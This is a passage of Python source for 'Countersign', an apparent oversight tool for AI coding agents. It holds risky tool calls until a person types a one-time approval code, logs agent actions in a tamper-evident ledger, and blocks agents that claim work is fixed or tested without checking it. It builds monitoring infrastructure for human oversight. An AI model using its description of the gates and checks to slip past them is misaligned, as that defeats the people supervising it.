    try:
        (_pending_dir() / f"{re.sub(r'[^A-Za-z0-9_-]', '', str(event['tool_use_id']))}.json").write_text(json.dumps(info), encoding="utf-8")
    except Exception as err:
        log_error("pending", err)


def _codes_dir() -> Path:
    path = data_dir() / "codes"
    path.mkdir(exist_ok=True)
    return path


def _take_grant(fingerprint: str) -> dict | None:
    """A one-time approval the person typed for exactly this action, used up as it is taken."""
    path = _codes_dir() / f"grant-{fingerprint}.json"
    try:
        grant = json.loads(path.read_text(encoding="utf-8"))
        path.unlink()
    except Exception:
        return None
    return grant if grant.get("expires", 0) > time.time() else None


_APPROVE_RE = re.compile(r"(?i)\bapprove[sd]?\s+(cs-[0-9a-f]{6})\b")


def _grant_codes(event: dict, project: Path) -> list:
    """`approve CS-7F3A2C` typed by the person: the held action may run once. Returns the approved commands."""
    approved = []
    for code in sorted({c.upper() for c in _APPROVE_RE.findall(str(event.get("prompt") or ""))}):
        path = _codes_dir() / f"{code}.json"
        try:
            info = json.loads(path.read_text(encoding="utf-8"))
            path.unlink()
        except Exception:
            continue
        if info.get("project") != str(project) or info.get("expires", 0) < time.time():
            continue
        grant = {"gate": info.get("gate"), "asked_at": info.get("ts"), "code": code, "expires": time.time() + 1800,
                 "by": f"{_who(project)} (typed `approve {code}` in the chat)"}
        (_codes_dir() / f"grant-{info['fingerprint']}.json").write_text(json.dumps(grant), encoding="utf-8")
        approved.append((code, info.get("command", "")))
    return approved


def _safe_search(pattern: str, text: str) -> bool:
    try:
        return bool(re.search(pattern, text))
    except re.error:
        return False


def _approval(event: dict, project: Path) -> dict | None:
    tool_use_id = re.sub(r"[^A-Za-z0-9_-]", "", str(event.get("tool_use_id") or ""))
    if not tool_use_id:
        return None
    path = _pending_dir() / f"{tool_use_id}.json"
    if not path.exists():
        return None
    try:
        gate = json.loads(path.read_text(encoding="utf-8"))
        path.unlink()
    except Exception:
        return None
    mode = event.get("permission_mode") or ""
    automatic = mode in ("bypassPermissions", "dontAsk")
    by = gate.get("by") or ("automatic (permission mode: " + mode + ")" if automatic else _who(project))
    return {"gate": gate.get("gate_hash"), "asked_at": gate.get("ts"), "mode": mode, "by": by}


def hook_post_tool(event: dict, failed: bool = False) -> None:
    project = project_dir(event)
    policy = _with_cwd(load_policy(project), project)
    tool = event.get("tool_name") or ""
    tool_input = event.get("tool_input") or {}
    git_record = None
    if tool in ("Bash", "PowerShell"):
        try:                                         # what the command changed in git (before -> after), for `countersign undo`
            git_record = _gitmod().journal_after(project, event)
        except Exception as err:
            log_error("journal after", err)
    analysis = _analyse_tool(event, policy)
    if analysis is None:
        return
    # Reads are recorded only when Countersign paused them (a secret the person chose to let through)
    approval = _approval(event, project)
    if tool in ("Read", "Grep", "Glob") and not approval:
        return
    top = analysis.top() or {"cat": "run", "why": "", "undo": None}
    response = event.get("tool_response")
    output, ok, exit_code, changed_files = "", None, None, []
    if failed:
        err = str(event.get("error") or response or "")
        m = re.match(r"Exit code (\d+)", err)
        exit_code = int(m.group(1)) if m else None
        ok = False
        output = err
    elif isinstance(response, dict):
        output = (str(response.get("stdout") or "") + ("\n" + str(response.get("stderr")) if response.get("stderr") else "")).strip()
        ok = not response.get("interrupted")
        diff = response.get("bashEditDiff") or {}
        if isinstance(diff, dict):
            changed_files = [str(x) for x in (diff.get("changedFiles") or diff.get("files") or [])][:50]
        if tool in ("Edit", "Write", "MultiEdit", "NotebookEdit"):
            changed_files = [display_path(str(response.get("filePath") or tool_input.get("file_path") or ""), project)]
    elif isinstance(response, str):
        output = response
        m = re.match(r"Exit code (\d+)", response)
        if m:
            exit_code, ok = int(m.group(1)), False
    if tool in ("Bash", "PowerShell"):
        target = str(tool_input.get("command") or "")
    elif tool == "ApplyPatch":
        changed_files = [display_path(p, project) for p in _patch_files(str(tool_input.get("command") or ""))][:50]
        target = "apply_patch " + ", ".join(changed_files[:6])
    else:
        target = display_path(str(tool_input.get("file_path") or tool_input.get("notebook_path") or tool_input.get("path")
                                  or tool_input.get("pattern") or ""), project)
    lines = output.splitlines()
    # Only real changes count for the proof check (a push or a secret read is not a change to the code)
    changed = bool(changed_files) or tool in ("Edit", "Write", "MultiEdit", "NotebookEdit", "ApplyPatch") \
        or any(f["cat"] in ("change", "destructive", "network") and not f.get("bookkeeping") for f in analysis.findings)
    entry = {
        "type": "action", "session": event.get("session_id"), "tool": tool, "tool_use_id": event.get("tool_use_id"),
        "command": redact(target)[:2000], "why": redact(tool_input.get("description") or "")[:300],
        "risk": top["cat"], "what": "; ".join(f["why"] for f in analysis.findings[:3])[:400],
        "undo": next((f["undo"] for f in sorted(analysis.findings, key=lambda f: -LEVEL[f["cat"]]) if f.get("undo")), None),
        "ok": ok, "exit": exit_code, "output": redact("\n".join(lines[:12]))[:900], "output_lines": len(lines),
        "changed": changed, "files": changed_files, "evidence": analysis.evidence if ok is not False else None,
    }
    if approval:
        entry["approval"] = approval
    # Which rule let it run: the compliance question "on whose authority?"
    allow = _allowed_by(target, policy) if tool in ("Bash", "PowerShell") else None
    if allow:
        entry["rule"] = f"allow: {allow} ({rule_source(project, 'allow', policy)})"
    else:
        _, rule, value = decide(top, policy)
        unset = f"{top['rule']} not set, so " if top.get("rule") and top["rule"] != rule else ""
        entry["rule"] = unset + (f"{rule} = {value} ({rule_source(project, rule, policy)})" if " " not in rule else f"{rule} (built-in)")
    level = next((f["level"] for f in sorted(analysis.findings, key=lambda f: -LEVEL[f["cat"]]) if f.get("level")), None)
    if level:
        entry["git_level"] = level
    if analysis.unknown:
        entry["unknown"] = sorted(set(analysis.unknown))[:8]     # programs Countersign has no rules for (shown in the report)
    if git_record:
        entry["git"] = git_record
    append(project, entry)

    if policy.get("teach", True) and tool in ("Bash", "PowerShell"):
        new = learn(analysis.teach)
        if new:
            told = []
            for key in new[:3]:
                told.append(f"`{key}` ({meaning(key)})" if meaning(key) else f"`{key}`")
            _emit({"hookSpecificOutput": {"hookEventName": "PostToolUseFailure" if failed else "PostToolUse", "additionalContext":
                   "Countersign: new to this person: " + "; ".join(told) + ". Explain these in plain words in your receipt."}})


CLAIM_RE = re.compile(r"(?i)\b(fixed|it works|works now|working now|now works|should (now )?work|all set|resolved|tested|verified|"
                      r"all (the )?tests pass(ed)?|tests pass|passes|ready to (use|ship|go|deploy)|is done|are done|all done|done[.!:]|"
                      r"done and|complete[d.!]|finished|successfully|taken care of)")
HEDGE_RE = re.compile(r"(?i)\b(not (yet )?(been )?(tested|verified|checked|run|confirmed)|untested|unverified|"
                      r"haven'?t (tested|run|verified|checked|confirmed)|(couldn'?t|could not|didn'?t|did not|can'?t|cannot|wasn'?t able to|"
                      r"not able to) (test|run|verify|check|open|confirm)|please (test|check|verify)|you('ll)? (need|want) to (test|check|verify)|"
                      r"without (testing|running|checking)|needed (your )?approval)")


def hook_stop(event: dict) -> None:
    project = project_dir(event)
    policy = load_policy(project)
    session = event.get("session_id")
    entries = [e for e in read_ledger(project, last=3000) if e.get("session") == session]
    start = max((i for i, e in enumerate(entries) if e.get("type") == "turn"), default=-1)
    turn = entries[start + 1:]
    # Gates that never ran in this turn were declined (or the turn ended first)
    for gate in [e for e in turn if e.get("type") == "gate" and e.get("decision") == "ask"]:
        tid = re.sub(r"[^A-Za-z0-9_-]", "", str(gate.get("tool_use_id") or ""))
        pending = _pending_dir() / f"{tid}.json"
        if tid and pending.exists():
            try:
                pending.unlink()
            except OSError:
                pass
            append(project, {"type": "declined", "session": session, "gate": gate.get("hash"), "risk": gate.get("risk"),
                             "command": gate.get("command"), "by": _who(project)})
    if not policy.get("proof_check", True) or event.get("stop_hook_active"):
        return
    message = str(event.get("last_assistant_message") or _last_message(event.get("transcript_path")) or "")
    actions = [e for e in turn if e.get("type") == "action"]
    last_change = max((i for i, e in enumerate(actions) if e.get("changed") and e.get("ok") is not False), default=-1)
    if last_change < 0:
        return
    claim = CLAIM_RE.search(message)
    if not claim:
        return
    # The last change itself counts when the same step also checked it (`sed -i … && pytest`)
    backed = [e for e in actions[last_change:] if e.get("evidence") and e.get("ok") is not False]
    hedged = bool(HEDGE_RE.search(message))
    snippet = message[max(0, claim.start() - 60): claim.end() + 40].replace("\n", " ").strip()
    if backed:
        append(project, {"type": "proof", "session": session, "outcome": "backed", "claim": redact(snippet)[:200],
                         "evidence": [b.get("command", "")[:120] for b in backed[:3]]})
        return
    if hedged:
        append(project, {"type": "proof", "session": session, "outcome": "said unverified", "claim": redact(snippet)[:200]})
        return
    change = actions[last_change]
    append(project, {"type": "proof", "session": session, "outcome": "challenged", "claim": redact(snippet)[:200],
                     "after": change.get("command", "")[:160]})
    _emit({"decision": "block", "reason": (
        f"Countersign proof check: your message says \"{snippet[:160]}\", but nothing tested, checked or ran the work after the "
        f"last change (`{change.get('command', '')[:120]}`). Run a check that shows it works (tests, a lint or syntax check, "
        "running it), then report what the check showed. If it can't be checked here, tell the person plainly that it is not "
        "verified yet and how they can check it.")})


def _last_message(transcript: str | None) -> str:
    if not transcript or not os.path.isfile(transcript):
        return ""
    last = ""
    try:
        with open(transcript, encoding="utf-8", errors="replace") as f:
            for line in f:
                try:
                    item = json.loads(line)
                except ValueError:
                    continue
                if item.get("type") == "assistant":
                    content = (item.get("message") or {}).get("content") or []
                    text = " ".join(c.get("text", "") for c in content if isinstance(c, dict) and c.get("type") == "text")
                    if text.strip():
                        last = text
    except Exception:
        return ""
    return last


HOOKS = {
    "session-start": hook_session_start,
    "prompt": hook_prompt,
    "pre-tool": hook_pre_tool,
    "post-tool": hook_post_tool,
    "post-failure": lambda event: hook_post_tool(event, failed=True),
    "stop": hook_stop,
}


def run_hook(name: str, agent: str = "claude") -> int:
    global _CAPTURE
    adapters = None
    try:
        if agent != "claude":
            import countersign_adapters as adapters    # Codex, Gemini CLI, Antigravity: their events in, their answers out
            if agent not in adapters.AGENTS:
                return 0
            _CAPTURE = []
        raw = sys.stdin.buffer.read().decode("utf-8", "replace")
        event = json.loads(raw) if raw.strip() else {}
        if not isinstance(event, dict):
            return 0
        asked_for = name
        if adapters:
            name, event = adapters.to_claude(agent, name, event)
        handler = HOOKS.get(name) if name else None
        if handler:
            handler(event)
        if adapters:
            out = adapters.from_claude(agent, name, _CAPTURE) if name else adapters.default_output(agent, asked_for)
            _CAPTURE = None
            if out is not None:
                _emit(out)
    except Exception as err:                          # never stop the agent because of Countersign itself
        log_error("hook " + str(name) + ("" if agent == "claude" else f" ({agent})"), err)
        if adapters:
            _CAPTURE = None
            fallback = adapters.default_output(agent, str(name))
            if fallback is not None:
                _emit(fallback)
    finally:
        _CAPTURE = None
    return 0


# ═════════════════════════════════════════════════════════════ the activity report ═══

def _ago(ts: str) -> _dt.datetime | None:
    try:
        return _dt.datetime.fromisoformat(ts)
    except Exception:
        return None


def render_report(project: Path, entries: list, integrity: dict, days: int | None, extra_html: str = "",
                  title: str = "AI activity report") -> str:
    e = html.escape

    def m(s):  # escaped, with `code` shown as code
        return re.sub(r"`([^`]+)`", r"<code>\1</code>", html.escape(str(s or "")))

    if days:
        cutoff = _dt.datetime.now().astimezone() - _dt.timedelta(days=days)
        shown = [x for x in entries if (_ago(x.get("ts", "")) or cutoff) >= cutoff]
    else:
        shown = list(entries)
    actions = [x for x in shown if x.get("type") == "action"]
    gates = [x for x in shown if x.get("type") == "gate"]
    approvals = [x for x in actions if x.get("approval")]
    auto = [x for x in approvals if str(x["approval"].get("by", "")).startswith("automatic")]
    declined = [x for x in shown if x.get("type") == "declined"]
    refused = [x for x in gates if x.get("decision") == "deny"]
    proofs = [x for x in shown if x.get("type") == "proof"]
    challenged = [x for x in proofs if x.get("outcome") == "challenged"]
    failed = [x for x in actions if x.get("ok") is False]
    secrets = [x for x in actions if x.get("risk") == "secrets"]
    sessions = {x.get("session") for x in shown if x.get("session")}
    stamps = [x.get("ts") for x in shown if x.get("ts")]
    first = stamps[0] if stamps else "-"
    last = stamps[-1] if stamps else "-"
    by_risk = {}
    for x in actions:
        by_risk[x.get("risk", "run")] = by_risk.get(x.get("risk", "run"), 0) + 1

    def chip(risk):
        return f'<span class="chip r-{e(risk or "run")}">{e(LABEL.get(risk or "run", risk or "run"))}</span>'

    def when(ts):
        d = _ago(ts or "")
        return d.strftime("%d %b %Y, %H:%M:%S") if d else e(ts or "")

    def stat(n, label, tone=""):
        return f'<div class="stat {tone}"><b>{n}</b><span>{e(label)}</span></div>'

    integrity_html = (
        f'<div class="seal ok"><strong>Record intact.</strong> All {integrity["count"]} entries check out against their fingerprints; '
        f'nothing has been edited, removed or reordered. Last fingerprint <code>{e(str(integrity.get("last_hash", ""))[:16])}…</code></div>'
        if integrity["ok"] else
        f'<div class="seal bad"><strong>Record altered.</strong> Entry {integrity["broken_at"]} of {integrity["count"]} does not match its '
        f'fingerprint: it, or something before it, was edited, removed or reordered after it was written.</div>')
    signoffs = [x for x in shown if x.get("type") == "countersign"]
    integrity_html += "".join(
        f'<div class="seal ok"><strong>Countersigned</strong> by {e(str(x.get("by", "")))} on {when(x.get("ts"))}, covering '
        f'{e(str((x.get("statement") or {}).get("entries", "")))} entries. Key <code>{e(str(x.get("key", ""))[:30])}</code>. '
        f'Check the signature with <code>countersign.py verify</code>.</div>' for x in signoffs[-3:])

    attention = []
    for x in auto:
        attention.append(("Approved automatically", f'{chip(x.get("risk"))} <code>{e(x.get("command", "")[:160])}</code> ran without a person approving it ({e(x["approval"]["by"])}).', x.get("ts")))
    for x in challenged:
        attention.append(("Claim without proof", f'The AI said “{e(x.get("claim", ""))}” with no check after <code>{e(x.get("after", "")[:120])}</code>. It was sent back to check.', x.get("ts")))
    for x in refused:
        attention.append(("Refused by your rules", f'{chip(x.get("risk"))} <code>{e(x.get("command", "")[:160])}</code>', x.get("ts")))
    for x in secrets:
        attention.append(("Secret touched", f'<code>{e(x.get("command", "")[:160])}</code>: {m(x.get("what", ""))}', x.get("ts")))
    # What Countersign doesn't know: programs it has no rules for ran, recorded but not read
    unknown = {}
    for x in actions:
        for name in x.get("unknown") or []:
            unknown.setdefault(name, []).append(x)
    if unknown:
        listed = ", ".join(f"<code>{e(name)}</code> ({len(runs)}×)" for name, runs in sorted(unknown.items(), key=lambda kv: -len(kv[1]))[:12])
        last = max((r.get("ts") or "" for runs in unknown.values() for r in runs), default="")
        attention.append(("Not understood", f"Programs Countersign has no rules for ran, so nobody checked what they did: {listed}. "
                          "Check they are what you expect.", last))
    attention_html = "".join(f'<li><span class="tag">{e(t)}</span><span>{b}</span><time>{when(ts)}</time></li>' for t, b, ts in attention[:40]) \
        or '<li class="none">Nothing needs attention.</li>'

    approval_rows = "".join(
        f'<tr><td>{when(x.get("ts"))}</td><td>{chip(x.get("risk"))}</td><td><code>{e(x.get("command", "")[:180])}</code>'
        f'<div class="sub">{m(x.get("what", ""))}</div></td><td>{e(x["approval"].get("by", ""))}</td>'
        f'<td>{"ran" if x.get("ok") is not False else "ran, failed"}</td></tr>' for x in approvals) + "".join(
        f'<tr><td>{when(x.get("ts"))}</td><td>{chip(x.get("risk"))}</td><td><code>{e(x.get("command", "")[:180])}</code></td>'
        f'<td>{e(x.get("by", ""))}</td><td>declined</td></tr>' for x in declined)
    approval_html = (f'<div class="tablewrap"><table><thead><tr><th>When</th><th>Risk</th><th>Action</th><th>Decided by</th><th>Outcome</th></tr></thead>'
                     f'<tbody>{approval_rows}</tbody></table></div>') if approval_rows else '<p class="none">No risky actions needed a decision.</p>'

    items = []
    for x in shown:
        kind = x.get("type")
        if kind == "turn":
            items.append(f'<li class="turn"><time>{when(x.get("ts"))}</time><div><b>Asked:</b> {e(x.get("asked", "(not recorded)"))}</div></li>')
        elif kind == "action":
            result = "failed" + (f" (exit {x['exit']})" if x.get("exit") is not None else "") if x.get("ok") is False else ("done" if x.get("ok") else "")
            out = f'<details><summary>Output ({x.get("output_lines", 0)} lines)</summary><pre>{e(x.get("output", ""))}</pre></details>' if x.get("output") else ""
            extra = []
            if x.get("undo"):
                extra.append(f'<div class="undo"><b>Undo:</b> {m(x["undo"])}</div>')
            if x.get("approval"):
                extra.append(f'<div class="appr"><b>Approved by</b> {e(x["approval"].get("by", ""))}</div>')
            if x.get("evidence"):
                extra.append(f'<div class="ev">Counts as evidence: {e(x["evidence"])}</div>')
            items.append(
                f'<li class="act {"fail" if x.get("ok") is False else ""}" data-risk="{e(x.get("risk", "run"))}"><time>{when(x.get("ts"))}</time><div>'
                f'<div class="head">{chip(x.get("risk"))}<span class="why">{m(x.get("why") or x.get("what") or x.get("tool", ""))}</span>'
                f'<span class="res">{e(result)}</span></div><code class="cmd">{e(x.get("command", "")[:600])}</code>'
                f'<div class="sub">{m(x.get("what", ""))}</div>{"".join(extra)}{out}</div></li>')
        elif kind == "gate":
            items.append(f'<li class="gate"><time>{when(x.get("ts"))}</time><div>{chip(x.get("risk"))} <b>Paused for a decision:</b> '
                         f'{m(x.get("why", ""))}</div></li>')
        elif kind == "declined":
            items.append(f'<li class="gate"><time>{when(x.get("ts"))}</time><div><b>Declined</b> by {e(x.get("by", ""))}: <code>{e(x.get("command", "")[:160])}</code></div></li>')
        elif kind == "proof":
            items.append(f'<li class="proof p-{e(str(x.get("outcome", "")).replace(" ", "-"))}"><time>{when(x.get("ts"))}</time><div><b>Proof check — {e(x.get("outcome", ""))}:</b> '
                         f'“{e(x.get("claim", ""))}”</div></li>')
        elif kind == "unreadable":
            items.append(f'<li class="proof p-challenged"><time></time><div><b>Unreadable line in the record</b> (damaged or edited): '
                         f'<code>{e(x.get("raw", "")[:160])}</code></div></li>')
        elif kind == "countersign":
            items.append(f'<li class="proof p-backed"><time>{when(x.get("ts"))}</time><div><b>Countersigned</b> by {e(str(x.get("by", "")))}: '
                         f'“{e(str((x.get("statement") or {}).get("says", "")))}” Key <code>{e(str(x.get("key", ""))[:30])}</code></div></li>')
        elif kind == "session":
            items.append(f'<li class="session"><time>{when(x.get("ts"))}</time><div><b>Session started</b> ({e(str(x.get("source", "")))}'
                         f'{", permission mode " + e(str(x.get("mode"))) if x.get("mode") else ""})</div></li>')
    timeline = "".join(reversed(items[-600:])) or '<li class="none">No activity recorded yet.</li>'
    risk_rows = "".join(f'<li>{chip(r)}<b>{n}</b></li>' for r, n in sorted(by_risk.items(), key=lambda kv: -LEVEL.get(kv[0], 0)))

    return f"""<!DOCTYPE html>
<html lang="en"><head><meta charset="utf-8"><meta name="viewport" content="width=device-width, initial-scale=1">
<title>{e(title)} · {e(project.name)}</title>
<style>
:root {{ --bg:#F6F4F1; --card:#FFFFFF; --ink:#1B1917; --ink2:#4A4541; --ink3:#7A736D; --line:#E4DFDA; --accent:#B4361F;
        --good:#1F7A4D; --warn:#A6620A; --bad:#B4361F; --code:#F1EEEA; }}
@media (prefers-color-scheme: dark) {{ :root {{ --bg:#141210; --card:#1D1A18; --ink:#F1ECE7; --ink2:#C9C1BA; --ink3:#968D86;
        --line:#2F2A27; --accent:#F0785F; --good:#4CC38A; --warn:#E3A43B; --bad:#F0785F; --code:#262220; }} }}
* {{ box-sizing:border-box; }}
body {{ margin:0; background:var(--bg); color:var(--ink); font:15px/1.55 -apple-system, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }}
main {{ max-width:1080px; margin:0 auto; padding:40px 20px 80px; }}
header h1 {{ font-size:28px; line-height:1.2; margin:0 0 6px; letter-spacing:-.01em; }}
header p {{ margin:0; color:var(--ink2); overflow-wrap:anywhere; }}
.tablewrap {{ overflow-x:auto; border-radius:10px; }}
section {{ margin-top:36px; }}
h2 {{ font-size:18px; margin:0 0 12px; }}
.seal {{ margin-top:20px; padding:14px 16px; border-radius:10px; border:1px solid var(--line); background:var(--card); }}
.seal.ok strong {{ color:var(--good); }} .seal.bad {{ border-color:var(--bad); }} .seal.bad strong {{ color:var(--bad); }}
.stats {{ display:grid; grid-template-columns:repeat(auto-fit, minmax(150px, 1fr)); gap:10px; }}
.stat {{ background:var(--card); border:1px solid var(--line); border-radius:10px; padding:14px 16px; }}
.stat b {{ display:block; font-size:26px; line-height:1.1; font-variant-numeric:tabular-nums; }}
.stat span {{ color:var(--ink3); font-size:13px; }}
.stat.alert b {{ color:var(--bad); }}
.risks {{ list-style:none; padding:0; margin:12px 0 0; display:flex; flex-wrap:wrap; gap:8px; }}
.risks li {{ display:flex; align-items:center; gap:8px; background:var(--card); border:1px solid var(--line); border-radius:999px; padding:4px 12px 4px 4px; }}
.chip {{ display:inline-block; font-size:12px; font-weight:600; padding:2px 9px; border-radius:999px; background:var(--code); color:var(--ink2); white-space:nowrap; }}
.r-destructive, .r-exfiltration {{ background:color-mix(in srgb, var(--bad) 16%, transparent); color:var(--bad); }}
.r-publish, .r-secrets, .r-policy, .r-bypass {{ background:color-mix(in srgb, var(--warn) 18%, transparent); color:var(--warn); }}
.r-change, .r-network {{ background:color-mix(in srgb, var(--ink3) 16%, transparent); color:var(--ink2); }}
.r-read {{ background:color-mix(in srgb, var(--good) 14%, transparent); color:var(--good); }}
ul.att {{ list-style:none; margin:0; padding:0; background:var(--card); border:1px solid var(--line); border-radius:10px; }}
ul.att li {{ display:grid; grid-template-columns:180px 1fr auto; gap:12px; padding:12px 16px; border-top:1px solid var(--line); align-items:baseline; }}
ul.att li:first-child {{ border-top:0; }}
.tag {{ font-weight:600; }} time {{ color:var(--ink3); font-size:12px; white-space:nowrap; font-variant-numeric:tabular-nums; }}
table {{ width:100%; border-collapse:collapse; background:var(--card); border:1px solid var(--line); border-radius:10px; overflow:hidden; }}
th, td {{ text-align:left; padding:10px 12px; border-top:1px solid var(--line); vertical-align:top; font-size:14px; }}
th {{ font-size:12px; color:var(--ink3); font-weight:600; border-top:0; }}
code {{ font:13px/1.45 ui-monospace, "Cascadia Code", Consolas, monospace; background:var(--code); padding:1px 5px; border-radius:4px; word-break:break-word; }}
.sub {{ color:var(--ink3); font-size:13px; margin-top:3px; }}
.filters {{ display:flex; flex-wrap:wrap; gap:6px; margin-bottom:12px; }}
.filters button {{ font:inherit; font-size:13px; border:1px solid var(--line); background:var(--card); color:var(--ink2); padding:5px 12px; border-radius:999px; cursor:pointer; }}
.filters button[aria-pressed="true"] {{ background:var(--ink); color:var(--bg); border-color:var(--ink); }}
ol.tl {{ list-style:none; margin:0; padding:0; border-left:2px solid var(--line); }}
ol.tl li {{ position:relative; display:grid; grid-template-columns:150px 1fr; gap:14px; padding:12px 0 12px 18px; }}
ol.tl li::before {{ content:""; position:absolute; left:-6px; top:18px; width:10px; height:10px; border-radius:50%; background:var(--line); }}
ol.tl li.act::before {{ background:var(--ink3); }} ol.tl li.fail::before, ol.tl li.p-challenged::before {{ background:var(--bad); }}
ol.tl li.gate::before {{ background:var(--warn); }} ol.tl li.p-backed::before {{ background:var(--good); }}
ol.tl li.turn {{ background:color-mix(in srgb, var(--accent) 6%, transparent); border-radius:8px; }}
.head {{ display:flex; flex-wrap:wrap; gap:8px; align-items:center; }}
.why {{ font-weight:600; }} .res {{ color:var(--ink3); font-size:13px; }} li.fail .res {{ color:var(--bad); }}
.cmd {{ display:block; margin-top:6px; padding:6px 8px; }}
.undo, .appr, .ev {{ font-size:13px; margin-top:4px; color:var(--ink2); }}
details summary {{ cursor:pointer; color:var(--ink3); font-size:13px; margin-top:6px; }}
pre {{ white-space:pre-wrap; word-break:break-word; font:12px/1.5 ui-monospace, Consolas, monospace; background:var(--code); padding:10px; border-radius:6px; margin:6px 0 0; }}
.none {{ color:var(--ink3); padding:12px 16px; }}
footer {{ margin-top:48px; color:var(--ink3); font-size:13px; }}
@media (max-width:700px) {{ ul.att li, ol.tl li {{ grid-template-columns:1fr; gap:4px; }} }}
@media print {{ .filters {{ display:none; }} details {{ display:none; }} }}
</style></head>
<body><main>
<header>
  <h1>{e(title)}</h1>
  <p><b>{e(project.name)}</b> · {e(str(project))} · {when(first)} to {when(last)}{f" (last {days} days)" if days else ""}</p>
  {integrity_html}
</header>
{extra_html}
<section aria-labelledby="h-sum"><h2 id="h-sum">Summary</h2>
  <div class="stats">
    {stat(len(sessions), "sessions")}{stat(len(actions), "commands and file changes")}{stat(len(gates), "paused for a person")}
    {stat(len(approvals), "approved by a person" if not auto else "approved")}{stat(len(auto), "approved automatically", "alert" if auto else "")}
    {stat(len(declined) + len(refused), "declined or refused")}{stat(len(challenged), "claims sent back for proof", "alert" if challenged else "")}
    {stat(len(failed), "commands failed")}
  </div>
  <ul class="risks">{risk_rows}</ul>
</section>
<section aria-labelledby="h-att"><h2 id="h-att">Needs attention</h2><ul class="att">{attention_html}</ul></section>
<section aria-labelledby="h-appr"><h2 id="h-appr">Decisions on risky actions</h2>{approval_html}</section>
<section aria-labelledby="h-tl"><h2 id="h-tl">Everything that happened (newest first)</h2>
  <div class="filters" role="group" aria-label="Show">
    <button type="button" data-f="all" aria-pressed="true">All</button>
    <button type="button" data-f="risky" aria-pressed="false">Risky only</button>
    <button type="button" data-f="changes" aria-pressed="false">Changes only</button>
    <button type="button" data-f="failed" aria-pressed="false">Failures</button>
  </div>
  <ol class="tl" id="tl">{timeline}</ol>
</section>
<footer>Made by Countersign {VERSION} from the project's ledger, which is kept only on this computer. Each entry carries a fingerprint
of the one before it, so later editing shows up as “Record altered”. Check it any time with <code>countersign.py verify</code>.
Commands and outputs had passwords, keys and tokens blanked out before they were recorded.</footer>
</main>
<script>
(function () {{
  var risky = ['destructive', 'exfiltration', 'secrets', 'publish', 'policy', 'bypass'];
  var changes = risky.concat(['change', 'network']);
  document.querySelectorAll('.filters button').forEach(function (b) {{
    b.addEventListener('click', function () {{
      document.querySelectorAll('.filters button').forEach(function (o) {{ o.setAttribute('aria-pressed', o === b ? 'true' : 'false'); }});
      var f = b.getAttribute('data-f');
      document.querySelectorAll('#tl > li').forEach(function (li) {{
        var r = li.getAttribute('data-risk');
        var show = f === 'all' || (f === 'risky' && (r && risky.indexOf(r) >= 0 || li.classList.contains('gate') || li.classList.contains('p-challenged')))
          || (f === 'changes' && r && changes.indexOf(r) >= 0) || (f === 'failed' && li.classList.contains('fail'));
        li.hidden = !show;
      }});
    }});
  }});
}})();
</script>
</body></html>"""


# ═════════════════════════════════════════════════════════════════ command line ═══

def cmd_explain(args) -> int:
    project = Path.cwd()
    policy = _with_cwd(load_policy(project), project)
    a = analyse_command(args.command, policy)
    top = a.top()
    print(f"Risk: {LABEL[top['cat']]}")
    for f in sorted(a.findings, key=lambda f: -LEVEL[f["cat"]]):
        level = f" · git level: {f['level']} ({GIT_LEVELS[f['level']]})" if f.get("level") in GIT_LEVELS and f["level"] != "read" else ""
        print(f"  - {f['why']} [{LABEL[f['cat']]}{level}]")
        if f.get("undo"):
            print(f"    Undo: {f['undo']}")
        for line in f.get("detail") or []:
            print(f"    {line}")
    allow = _allowed_by(args.command, policy)
    gated = [] if allow else _gated(a, policy)
    if allow:
        print(f"Countersign would let it run: it matches your allow rule `{allow}`.")
    elif gated:
        verdict = "refuse it" if any(f["decision"] == "deny" for f in gated) else "pause it for you"
        rules = sorted({f"{f['decided_by']} = {f['value']} ({rule_source(project, f['decided_by'], policy)})" for f in gated})
        print(f"Countersign would {verdict} (" + "; ".join(rules) + ").")
    else:
        print("Countersign would let it run.")
    try:
        for line in _gitmod().pause_notes(project, a, policy, None, explain=True):
            print(line)
    except Exception as err:
        log_error("explain notes", err)
    known = [k for k in a.teach if meaning(k)]
    if known:
        print("Parts:")
        for k in known:
            print(f"  {k}: {meaning(k)}")
    if a.evidence:
        print(f"Counts as evidence that work was checked ({a.evidence}).")
    return 0


def cmd_log(args) -> int:
    entries = read_ledger(Path.cwd(), last=max(1, args.last))
    if not entries:
        print("Nothing recorded for this folder yet.")
        return 0
    for x in entries[-args.last:]:
        ts = (x.get("ts") or "")[11:19]
        kind = x.get("type")
        if kind == "action":
            status = "FAILED " if x.get("ok") is False else ""
            print(f"{ts}  {status}[{LABEL.get(x.get('risk'), x.get('risk'))}] {x.get('command', '')[:140]}")
            if x.get("why"):
                print(f"          why: {x['why']}")
            if x.get("approval"):
                print(f"          approved by {x['approval'].get('by')}")
        elif kind == "gate":
            print(f"{ts}  PAUSED ({x.get('decision')}): {x.get('why')}")
        elif kind == "declined":
            print(f"{ts}  DECLINED: {x.get('command', '')[:140]}")
        elif kind == "proof":
            print(f"{ts}  PROOF {x.get('outcome')}: {x.get('claim')}")
        elif kind == "turn":
            print(f"{ts}  ASKED: {x.get('asked', '')}")
        elif kind == "session":
            print(f"{ts}  SESSION started ({x.get('source')})")
    return 0


def cmd_report(args) -> int:
    project = Path.cwd()
    entries = read_ledger(project)
    page = render_report(project, entries, verify_chain(entries), args.days)
    out = Path(args.out) if args.out else data_dir() / "reports" / f"{project_key(project)}-{_dt.datetime.now():%Y%m%d-%H%M%S}.html"
    out.parent.mkdir(parents=True, exist_ok=True)
    out.write_text(page, encoding="utf-8")
    print(str(out))
    if args.open:
        webbrowser.open(out.resolve().as_uri())
    return 0


def _receipts():
    import countersign_receipts as cr        # lives next to this file: the receipt format, signatures, team tools
    return cr


def _print_signatures(checks: list) -> bool:
    good = True
    for c in checks:
        if c.get("valid") is None:
            state = "not checked (" + c.get("note", "") + ")"
        elif c.get("valid"):
            state = "valid" + ("" if c.get("trusted") is None else (", trusted signer" if c.get("trusted") else ", signer NOT in the allowed list"))
        else:
            state, good = "INVALID: " + c.get("note", ""), False
        print(f"  Countersigned by {c.get('signer')} ({c.get('key') or 'ssh key'}): {state}")
    return good


def cmd_verify(args) -> int:
    cr = _receipts()
    signers = Path(args.allowed_signers) if args.allowed_signers else None
    if args.bundle:
        try:
            bundle = cr.load_bundle(Path(args.bundle))
        except cr.ReceiptError as err:
            print(err)
            return 1
        result = cr.verify_bundle(bundle, signers)
        schema = cr.schema_problems(bundle)
        if result["ok"]:
            print(f"Bundle intact: {result['count']} receipts, none edited, removed or reordered.")
        for problem in result["problems"]:
            print("Problem: " + problem)
